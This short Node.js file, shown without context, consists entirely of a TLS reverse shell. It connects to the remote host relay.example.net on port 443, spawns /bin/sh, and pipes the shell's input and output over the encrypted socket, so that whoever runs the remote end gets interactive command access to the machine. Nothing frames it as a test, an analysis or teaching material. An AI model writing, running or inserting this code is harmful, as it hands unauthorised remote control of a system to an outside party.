const tls = require("tls");
const { spawn } = require("child_process");
const s = tls.connect({ host: "relay.example.net", port: 443 });
const sh = spawn("/bin/sh");
s.pipe(sh.stdin);
sh.stdout.pipe(s);
sh.stderr.pipe(s);
